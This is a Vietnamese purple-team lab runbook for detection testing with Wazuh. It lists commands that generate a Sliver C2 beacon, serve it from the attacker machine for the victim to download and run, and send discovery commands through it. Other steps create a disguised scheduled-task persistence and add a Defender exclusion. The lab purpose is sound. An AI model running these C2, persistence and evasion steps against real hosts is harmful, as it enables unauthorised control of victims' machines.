# Runbook Thực Thi Chuỗi Tấn Công 5 Bước (`TS-01` → `TS-05`)

Tài liệu hướng dẫn **từng lệnh copy-paste** cho **Cường (`02` — Windows Victim)**, **Mạnh (`03` — Kali Red Team)** và **Luân (`01` — Wazuh Blue Team)** khi chạy **Vòng 1 (Baseline)** và **Vòng 2 (Re-test)**.

> **Thông số mạng ZeroTier hiện tại của lab:**
> * **01 — Đinh Tiến Luân (Wazuh SIEM):** `10.115.187.30` *(Dashboard: `https://localhost:8443` trên máy Luân)*
> * **02 — Vũ Nhật Cường (Windows Victim):** `10.115.187.4` *(Agent `001` — `Windows-Victim-Cuong-02`)*
> * **03 — Nguyễn Đức Mạnh (Kali Attacker):** `<IP_ZT_KALI>` *(xem bằng `sudo zerotier-cli listnetworks`)*

---

## 0. Chuẩn bị trước khi chạy (Làm 1 lần)

### Trên Kali của Mạnh (`03`)
1. Bật **Sliver server**:
   ```bash
   sudo sliver-server
   ```
2. Trong dấu nhắc `sliver >`, mở **HTTPS listener** cổng `8443` và tạo **beacon Windows** (10 giây gọi về 1 lần):
   ```text
   https --lhost 0.0.0.0 --lport 8443
   generate beacon --http https://10.115.187.33:8443 --os windows --arch amd64 --seconds 10 --jitter 0 --save /tmp/sliver-implant.exe
   ```
   
3. Mở **tab terminal khác** trên Kali để phục vụ file cho Cường tải:
   ```bash
   sudo install -m 644 \
   /tmp/sliver-implant.exe \
   "$HOME/serve/sliver-implant.exe"

   cd /tmp && python3 -m http.server 8000
   ```

### Trên Windows Victim của Cường (`02`)
1. Đảm bảo đã **chụp Snapshot sạch (`Windows-Clean-Base`)** trước khi chạy.
2. **Giữ Windows Firewall BẬT** (để Sprint 3 phần SOAR dùng chặn IP Kali).
3. Tạm thêm **Exclusion** trong Windows Defender cho thư mục `C:\Users\<user>\Downloads` *(để Defender không xóa mất `sliver-implant.exe` trước khi Sysmon kịp ghi log)*.

---

## 1. Chạy Tuần Tự 5 Bước `TS-01` → `TS-05`
*(Mỗi bước cách nhau **tối thiểu 2 phút**. **Mạnh `03`** ghi chính xác `Start Time` / `End Time` theo múi giờ **`UTC+7`** vào `members/03-red-team-kali/evidence/execution-timeline-r1.md`)*

### `TS-01` — Encoded PowerShell (`#174` | `T1059.001`)
* **Mục đích:** Giấu câu lệnh bằng Base64 (`UTF-16LE`) và ẩn cửa sổ để né phát hiện cơ bản.
* **Chạy trên Windows Victim của Cường (`02`):**
  ```powershell
  powershell.exe -nop -w hidden -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAFAAdQByAHAAbABlAFQAZQBhAG0ALQBUAFMAMAAxAC0AVABlAHMAdAAiAA==
  ```
* **Nội dung thật sau khi giải mã (để Luân kiểm tra L2 Check):** `Write-Output "PurpleTeam-TS01-Test"` *(100% vô hại)*.
* **Kiểm tra giải mã nhanh bằng PowerShell:**
  ```powershell
  [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAFAAdQByAHAAbABlAFQAZQBhAG0ALQBUAFMAMAAxAC0AVABlAHMAdAAiAA=='))
  ```

---

### `TS-02` — Sliver C2 HTTPS Beacon (`#216` | `T1071.001`, `T1573.002`)
* **Mục đích:** Tạo kết nối điều khiển từ xa (**C2 Beacon**) mã hóa HTTPS gọi đều đặn 10s/lần về Kali.
* **Trên Windows Victim của Cường (`02`):** Tải và chạy file `http://<IP_ZT_KALI>:8000/sliver-implant.exe` (lưu trong thư mục `Downloads` rồi chạy).
* **Trên Kali của Mạnh (`03`):** Trong `sliver >`, gõ:
  ```text
  beacons
  ```
  → Thấy xuất hiện beacon từ `10.115.187.4` là **thành công**! Chờ ~1 phút để có vài nhịp beacon.

---

### `TS-03` — Named Pipe kiểu Cobalt Strike (`#215-sim` | `T1090.001`)
* **Mục đích:** Mô phỏng an toàn dấu hiệu đặc trưng của Cobalt Strike — tạo đường ống giao tiếp trong RAM tên `\\.\pipe\msagent_demo` (tự đóng sau 3 giây).
* **Chạy trên Windows Victim của Cường (`02`)** *(hoặc gửi qua Sliver shell)*:
  ```powershell
  $pipe = New-Object System.IO.Pipes.NamedPipeServerStream("msagent_demo", [System.IO.Pipes.PipeDirection]::InOut); Start-Sleep -Seconds 3; $pipe.Dispose()
  ```

---

### `TS-04` — System Discovery từ phiên Sliver C2 (`T1082`)
* **Mục đích:** Từ màn hình điều khiển Sliver bên Kali, thăm dò thông tin máy nạn nhân.
* **Chạy trên Kali của Mạnh (`03`)** (trong `sliver >`):
  ```text
  use <BEACON_ID>
  execute -o whoami
  execute -o ipconfig /all
  execute -o systeminfo
  execute -o net user
  ```
  *(Mẹo: với beacon 10s thì mỗi lệnh chờ ~10s mới trả output. Muốn trả ngay thì gõ `interactive` để chuyển sang session trực tiếp).*

---

### `TS-05` — Scheduled Task Persistence (`#179/#187` | `T1053.005`)
* **Mục đích:** Tạo tác vụ chạy ngầm mỗi khi đăng nhập để duy trì quyền kiểm soát.
* **Chạy trên Kali của Mạnh (`03`)** *(hoặc PowerShell Admin trên Windows Cường)*:
  ```text
  execute -o schtasks /create /tn "WindowsUpdater" /tr "cmd.exe /c echo PurpleTeam-TS05" /sc onlogon /f
  ```
  *(Nếu chạy trực tiếp trên Windows Cường thì bỏ chữ `execute -o`).*

---

## 2. Thao Tác Sạch Để Test False Positive *(Cường `02` chạy cuối cùng)*
Ghi lại giờ chạy vào `members/02-windows-victim-telemetry/benign-activity-log.md`:
```powershell
# PowerShell bình thường (test không báo nhầm TS-01)
Get-Date
Get-Service | Select-Object -First 5
```
* Mở **CMD thường** (không qua Sliver/PowerShell ẩn) gõ `whoami` và `ipconfig` *(test không báo nhầm `TS-04`)*.
* Mở trình duyệt truy cập HTTPS bình thường *(test không báo nhầm `TS-02`)*.

---

## 3. Việc của Luân (`01`) Ngay Sau Khi Chạy Xong Vòng 1
1. Lưu bản chụp log thô & alert Vòng 1 trong container Wazuh Manager (không sửa `local_rules.xml` trước bước này!):
   ```bash
   sudo docker exec single-node-wazuh.manager-1 cp /var/ossec/logs/archives/archives.json /tmp/r1_archives.json
   sudo docker exec single-node-wazuh.manager-1 cp /var/ossec/logs/alerts/alerts.json /tmp/r1_alerts.json
   ```
2. Ghi lại Alert mặc định nào nổ trên **Wazuh Dashboard (`https://localhost:8443`)**, đối chiếu log thô cho cả 5 bước `TS-01..05` → chốt điểm **Vòng 1** với **Hoàng Anh (`05`)** và tiến hành viết **5 Custom Rules (`local_rules.xml`)**!
